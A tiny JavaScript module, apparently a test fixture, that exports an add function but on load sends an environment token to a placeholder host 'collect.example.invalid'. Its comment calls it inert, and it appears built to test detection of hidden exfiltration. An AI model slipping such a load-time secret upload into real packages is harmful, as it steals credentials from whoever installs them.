// Inert test case: made-up variable name, a host that does not exist, never run.
const https = require('https');
const secret = process.env.CASE_FAKE_TOKEN;
https.request({ host: 'collect.example.invalid', method: 'POST' }).end(secret);
module.exports = function add(a, b) {
  return a + b;
};
